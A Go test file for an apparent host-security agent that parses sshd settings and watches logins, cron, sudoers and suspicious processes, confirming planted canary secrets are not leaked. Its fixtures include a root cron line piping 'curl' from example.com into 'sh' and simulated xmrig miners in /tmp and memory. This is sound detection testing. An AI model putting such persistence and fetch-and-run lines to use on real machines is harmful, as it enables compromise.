// SPDX-License-Identifier: AGPL-3.0-only

package security

import (
	"context"
	"encoding/json"
	"fmt"
	"io/fs"
	"net/netip"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/watchlog-light/watchlog/agent/internal/canary"
	"github.com/watchlog-light/watchlog/agent/internal/collectors/procs"
	"github.com/watchlog-light/watchlog/agent/internal/ebpf"
	"github.com/watchlog-light/watchlog/agent/internal/security/pkgs"
	"github.com/watchlog-light/watchlog/agent/internal/security/programs"
	"github.com/watchlog-light/watchlog/agent/internal/security/who"
)

func TestWhoseLoginsGiveNoShell(t *testing.T) {
	s, err := readSSHD(files(map[string]string{"etc/ssh/sshd_config": `AuthorizedKeysFile .ssh/authorized_keys /etc/ssh/Keys/%u
Include /etc/ssh/sshd_config.d/*.conf
Match Group sftponly,upload* User !ana,*
  ForceCommand internal-sftp -d /in
Match User bastion
  ForceCommand /usr/local/bin/record-shell
Match User backup Address 10.0.0.0/8
  ForceCommand internal-sftp
Match User git
  AuthorizedKeysCommand /opt/gitlab/embedded/service/gitlab-shell/bin/gitlab-shell-authorized-keys-check git %u %k
  AuthorizedKeysCommandUser git
`, "etc/ssh/sshd_config.d/10.conf": "Match User copies\nForceCommand /usr/bin/rrsync -ro /srv\n"}))
	if err != nil {
		t.Fatal(err)
	}
	if got := fmt.Sprint(s.keyFiles()); got != "[.ssh/authorized_keys /etc/ssh/Keys/%u]" {
		t.Errorf("key files %s", got)
	}
	for _, c := range []struct {
		user, groups string
		want         bool
	}{{"shop", "sftponly", true}, {"shop", "users uploaders", true}, {"ana", "sftponly", false}, {"shop", "users", false}, {"bastion", "", false},
		{"backup", "", false}, {"git", "", true}, {"copies", "", true}, {"root", "root", false}} {
		if got := s.forces(c.user, strings.Fields(c.groups)); got != c.want {
			t.Errorf("%s in %q: %v", c.user, c.groups, got)
		}
	}
}

func TestSettingsAsAText(t *testing.T) {
	one, _ := readSSHD(files(map[string]string{"etc/ssh/sshd_config": "Port 22\nPasswordAuthentication no\nAllowUsers ana\nAllowUsers eva\nMatch all\nPermitRootLogin no\n"}))
	same, _ := readSSHD(files(map[string]string{"etc/ssh/sshd_config": "# mine\n\n  port   22\nPasswordAuthentication=no   # why\nAllowUsers ana\nallowusers eva\nMatch all\n\tPermitRootLogin no\n"}))
	other, _ := readSSHD(files(map[string]string{"etc/ssh/sshd_config": "Port 22\nPasswordAuthentication no\nAllowUsers ana\nAllowUsers eva\nMatch all\nPermitRootLogin yes\n"}))
	text, values := one.text()
	if again, _ := same.text(); again != text {
		t.Errorf("only comments and spaces changed:\n%s\n%s", text, again)
	}
	if again, moved := other.text(); again == text || moved["permitrootlogin"] != "yes" {
		t.Errorf("a change wasn't seen: %v", moved)
	}
	if fmt.Sprint(values) != "map[allowusers:ana eva passwordauthentication:no permitrootlogin:no]" {
		t.Errorf("%v", values)
	}
}

// What somebody writes down without changing what sshd does is no change; what has an effect is one.
func TestSettingsAreComparedByWhatTheyMean(t *testing.T) {
	const base = "Include /etc/ssh/sshd_config.d/*.conf\nPasswordAuthentication no\nUsePAM yes\n"
	text := func(main, drop string) (string, map[string]string) {
		t.Helper()
		s, err := readSSHD(files(map[string]string{"etc/ssh/sshd_config": main, "etc/ssh/sshd_config.d/40.conf": drop}))
		if err != nil {
			t.Fatal(err)
		}
		return s.text()
	}
	before, had := text(base, "")
	for _, c := range []struct{ name, main, drop string }{
		{"the defaults written down", base, "Port 22\nPermitTunnel no\nPermitRootLogin prohibit-password\nX11Forwarding NO\nMaxAuthTries 6\nAuthorizedKeysFile .ssh/authorized_keys .ssh/authorized_keys2\n"},
		{"an older name of a default", base, "PermitRootLogin without-password\nChallengeResponseAuthentication yes\n"},
		{"the same once more, below", base + "PasswordAuthentication no\nUsePAM yes\n", ""},
		{"a line that comes too late", base + "PasswordAuthentication yes\n", ""},
	} {
		if now, values := text(c.main, c.drop); now != before || fmt.Sprint(values) != fmt.Sprint(had) {
			t.Errorf("%s: %q %v, it was %q %v", c.name, now, values, before, had)
		}
	}
	for _, c := range []struct{ name, main, drop, key string }{
		// The first line wins, so the default above a stricter line has an effect.
		{"a default above a stricter line", base, "PasswordAuthentication yes\n", "passwordauthentication"},
		{"root with a password", base, "PermitRootLogin yes\n", "permitrootlogin"},
		{"a tunnel", base, "PermitTunnel yes\n", "permittunnel"},
		{"one more port", base, "Port 22\nPort 2222\n", "port"},
		{"another port", base, "Port 2222\n", "port"},
		{"keys from elsewhere", base, "AuthorizedKeysFile .ssh/authorized_keys /etc/ssh/all\n", "authorizedkeysfile"},
		{"for one user only", base, "Match User eva\nPasswordAuthentication yes\n", ""},
		{"a stricter line gone", "Include /etc/ssh/sshd_config.d/*.conf\nUsePAM yes\n", "", "passwordauthentication"},
	} {
		now, values := text(c.main, c.drop)
		if now == before {
			t.Errorf("%s: not seen", c.name)
		}
		if c.key != "" && values[c.key] == had[c.key] {
			t.Errorf("%s: %s isn't named: %v", c.name, c.key, values)
		}
	}
}

// A password typed as a name, a key, a command line and a token: none of them is in what the
// machine sends, keeps or logs (docs/security.md).
func TestPlantedSecretsStayInALookAtPeople(t *testing.T) {
	const v = canary.Value
	root := t.TempDir()
	put := func(name, text string) {
		t.Helper()
		p := filepath.Join(root, name)
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(text), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	now := time.Now()
	stamp := func(ago time.Duration) string { return now.Add(-ago).Format(time.RFC3339Nano) }
	put("etc/machine-id", "00112233445566778899aabbccddeeff\n")
	put("etc/passwd", "root:x:0:0:"+v+":/root:/bin/bash\nana:x:1000:1000:"+v+":/home/ana:/bin/bash\n")
	put("etc/group", "sudo:x:27:ana\n")
	put("etc/shadow", "root:"+v+":1::::::\n")
	put("etc/ssh/sshd_config", "AllowUsers ana "+v+"\nBanner /etc/"+v+"\nForceCommand /srv/"+v+"\n")
	put("etc/ssh/ssh_host_ed25519_key", v)
	put("etc/sudoers", "ana ALL=(ALL) ALL # "+v+"\n")
	put("var/lib/dpkg/status", "Package: sudo\nStatus: install ok installed\nVersion: 1\nDescription: "+v+"\n")
	put("var/lib/dpkg/info/sudo.list", "/usr/bin/sudo\n")
	put("proc/modules", "")
	put("home/ana/.bash_history", "mysql -p"+v+"\n")
	put("home/ana/.ssh/authorized_keys", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIJx0Tn7Zo1xq3Zz4q6V0kBvZ2mM3Yk0Q1c5m3p7d9f2a "+v+"\n")
	put("var/log/auth.log", strings.Join([]string{
		stamp(5*time.Minute) + " web-1 sshd[70]: Invalid user " + v + " from 203.0.113.9 port 4711",
		stamp(5*time.Minute) + " web-1 sshd[70]: Failed password for invalid user " + v + " from 203.0.113.9 port 4711 ssh2",
		stamp(4*time.Minute) + " web-1 sudo:      ana : TTY=pts/0 ; PWD=/home/ana ; USER=root ; COMMAND=/usr/bin/mysql -p" + v,
		stamp(3*time.Minute) + " web-1 sshd[71]: Accepted publickey for ana from 198.51.100.7 port 4712 ssh2: ED25519-CERT SHA256:x ID " + v + " (serial 0) CA ED25519 SHA256:K+6EEHN8GJY1ogwG0Zeu2UQMjoZwiJad0D2uJDp+Q6g",
		stamp(2*time.Minute) + " web-1 sshd[72]: Received disconnect from 198.51.100.7 port 4712:11: " + v, "",
	}, "\n"))
	db := &pkgs.Database{Root: root}
	l := &Looker{Node: "web-1", Root: os.DirFS(root), Proc: os.DirFS(root + "/proc"), Doors: func() ([]procs.Door, bool) { return nil, true },
		Holes: &Holes{Root: root, Packages: db}, Now: func() time.Time { return now }}
	memory := filepath.Join(root, "var/lib/watchlog-agent/security.json")
	put("var/lib/watchlog-agent/buffer/x", "")
	l.Follow(root, nil, db, memory)
	l.Look(context.Background())
	// Everything that is new is told by its name: so must be nothing that isn't one.
	put("home/ana/.ssh/authorized_keys", `environment="TOKEN=`+v+`" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAx0Tn7Zo1xq3Zz4q6V0kBvZ2mM3Yk0Q1c5m3p7d9f2b `+v+"\n")
	put("etc/cron.d/x", "* * * * * root curl -H 'Authorization: Bearer "+v+"' https://example.com/x | sh\n")
	put("etc/sudoers", "ana ALL=(ALL) NOPASSWD: /srv/"+v+"\n")
	now = now.Add(time.Minute)
	r := l.Look(context.Background())
	tries := l.Tries()
	if len(r.Logins) != 1 || r.Logins[0].User != "ana" || r.Logins[0].Key == "" || len(tries.Who) != 1 || !tries.Who[0].Other || r.Changes == nil ||
		len(r.Changes.Keys) != 1 || r.Changes.Keys[0].Name != "ana" || len(r.Changes.Jobs) != 1 || r.Changes.Sudo.Free != 1 {
		b, _ := json.Marshal([]any{r, tries})
		t.Fatalf("the planted machine wasn't looked at: %s", b)
	}
	sent, err := json.Marshal([]any{r, tries})
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(string(sent), v) {
		t.Errorf("sent: %s", sent)
	}
	kept, err := os.ReadFile(memory)
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(string(kept), v) || strings.Contains(string(kept), "ana") {
		t.Errorf("kept: %s", kept)
	}
	if p := canary.In([]any{r, tries}); p != "" {
		t.Errorf("held in %s", p)
	}
	for _, p := range []string{PartLogins, "users", "keys", "cron", "sudoers", "sshd"} {
		if r.Looked[p] != OK {
			t.Errorf("%s: %s", p, r.Looked[p])
		}
	}
}

// kernel is a made-up one with the programs that run.
type kernel struct{ running []ebpf.Looked }

func (k *kernel) All() ([]ebpf.Looked, error)          { return k.running, nil }
func (*kernel) Ask(func() error) (ebpf.Looked, bool)   { return ebpf.Looked{}, false }
func (*kernel) Scans() []ebpf.Scan                     { return nil }
func (*kernel) Lost() map[ebpf.GuardKind]uint64        { return nil }
func (*kernel) SetSecrets(map[ebpf.FileID]uint8) error { return nil }
func (*kernel) SetMarks(uint8, []netip.AddrPort) error { return nil }
func (*kernel) SetDoors([]uint16) error                { return nil }

// The same for programs: of one that is out of place its path is sent and whom it talks to, and
// nothing of its command line, its environment, what it read, looked up or calls itself.
func TestPlantedSecretsStayInALookAtPrograms(t *testing.T) {
	const v = canary.Value
	root := t.TempDir()
	put := func(name, text string) {
		t.Helper()
		p := filepath.Join(root, name)
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(text), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	now := time.Now()
	put("etc/machine-id", "00112233445566778899aabbccddeeff\n")
	put("etc/passwd", "root:x:0:0::/root:/bin/bash\n"+v+":x:1000:1000::/home/"+v+":/bin/bash\n"+v+":x:1001:1001::/work/"+v+":/bin/bash\n")
	put("etc/shadow", v)
	put("etc/ssh/sshd_config", "")
	put("root/.ssh/id_"+v, v)
	put("root/.aws/credentials", v)
	put("var/log/auth.log", now.Add(-time.Minute).Format(time.RFC3339Nano)+" web-1 sshd[70]: Accepted publickey for root from 198.51.100.7 port 4712 ssh2: ED25519 SHA256:x\n")
	put("etc/cron.d/x", "* * * * * root /tmp/.x --password "+v+"\n")
	for _, f := range []string{"cmdline", "environ", "comm", "status"} {
		put("proc/80/"+f, v+"\x00-p"+v)
		put("proc/81/"+f, "["+v+"]\x00"+v)
	}
	db := &pkgs.Database{Root: root}
	l := &Looker{Node: "web-1", Root: os.DirFS(root), Proc: os.DirFS(root + "/proc"), Doors: func() ([]procs.Door, bool) { return nil, true },
		Now: func() time.Time { return now }}
	memory := filepath.Join(root, "state/security.json")
	put("state/x", "")
	l.Follow(root, nil, db, memory)
	k := &kernel{}
	w := &programs.Watch{Kernel: k, Can: ebpf.GuardCan{All: true, Files: true, Logs: true, Enter: true},
		Place: func(c uint64, _ uint32) (who.Place, bool) { return who.Place{Kind: who.Login}, true }}
	l.Guard(w, root, root+"/proc", db)
	if err := w.Take(programs.Known{Date: now.UTC().Format("2006-01-02"), Pools: []string{".mine.example"}, Relays: []string{"203.0.113.7:9001"}}); err != nil {
		t.Fatal(err)
	}
	l.Look(context.Background())
	pool := netip.MustParseAddr("203.0.113.50")
	w.Answer(7, v+".mine.example", []netip.Addr{pool})
	started := func(pid uint32, flags uint32, names ...string) ebpf.Program {
		p := ebpf.Program{PID: pid, Ino: uint64(pid), Comm: v, Flags: flags, Cgroup: 7, Session: 3, Names: names, Depth: len(names), Up: []ebpf.Up{{PID: 69, Exe: "memfd:" + v}}}
		w.Event(ebpf.GuardEvent{Kind: ebpf.GuardStart, Program: p})
		k.running = append(k.running, ebpf.Looked{Program: p, Conns: []ebpf.Conn{{Addr: pool, Port: 3333, Established: true}}})
		return p
	}
	x := started(80, ebpf.ProgTemp, ".x", "tmp")
	started(81, ebpf.ProgMemory, "memfd:"+v)
	home := started(82, ebpf.ProgMiner, "xmrig", v, "home")
	started(83, ebpf.ProgMiner, "xmrig", v, "work") // a home that lies elsewhere
	// Of a deep path the kernel tells the last ten names: here the first of them is the home's.
	deep := []string{"xmrig", "b", "c", "d", "e", "f", "g", "h", "i", v, "home", "data"}
	for i := range 2 {
		p := ebpf.Program{PID: 84 + uint32(i), Ino: 84, Comm: v, Flags: ebpf.ProgMiner, Cgroup: 7, Session: 3, Names: deep[:10], Depth: 11 + i} //nolint:gosec // small
		w.Event(ebpf.GuardEvent{Kind: ebpf.GuardStart, Program: p})
		k.running = append(k.running, ebpf.Looked{Program: p})
	}
	for kind := range uint32(5) {
		w.Event(ebpf.GuardEvent{Kind: ebpf.GuardRead, Program: x, A: kind, File: v})
	}
	w.Event(ebpf.GuardEvent{Kind: ebpf.GuardRead, Program: x, A: ebpf.SecretToken, File: v})
	w.Event(ebpf.GuardEvent{Kind: ebpf.GuardDeleted, Program: x, File: v})
	w.Event(ebpf.GuardEvent{Kind: ebpf.GuardWrote, Program: home, File: v})
	now = now.Add(2 * time.Minute)
	r := l.Look(context.Background())
	sent, err := json.Marshal(r)
	if err != nil {
		t.Fatal(err)
	}
	paths := map[string]programs.Program{}
	for _, p := range r.Programs {
		paths[p.Path] = p
	}
	seen := len(paths) == 5 && len(paths["/tmp/.x"].Did) > 0 && len(paths["/tmp/.x"].To) > 0 && paths["/tmp/.x"].To[0].Name == "mine.example"
	for _, p := range []string{"", "/home/***/xmrig", "/work/***/xmrig", "/…/f/e/d/c/b/xmrig"} {
		_, there := paths[p]
		seen = seen && there
	}
	if !seen {
		t.Errorf("the planted programs weren't looked at: %s", sent)
	}
	if strings.Contains(string(sent), v) {
		t.Errorf("sent: %s", sent)
	}
	if p := canary.In(r); p != "" {
		t.Errorf("held in %s", p)
	}
	if kept, err := os.ReadFile(memory); err != nil || strings.Contains(string(kept), v) {
		t.Errorf("kept: %s %v", kept, err)
	}
}

func TestWithoutSSHThereAreNoLogins(t *testing.T) {
	root := t.TempDir()
	l := &Looker{Node: "node-1", Root: os.DirFS(root), Proc: os.DirFS(root), Doors: func() ([]procs.Door, bool) { return nil, true }}
	l.Follow(root, fs.FS(os.DirFS(root)), &pkgs.Database{Root: root}, "")
	r := l.Look(context.Background())
	if r.Looked[PartLogins] != WhyAbsent || r.Looked["sshd"] != WhyAbsent || r.Logins != nil {
		t.Errorf("%v", r.Looked)
	}
}
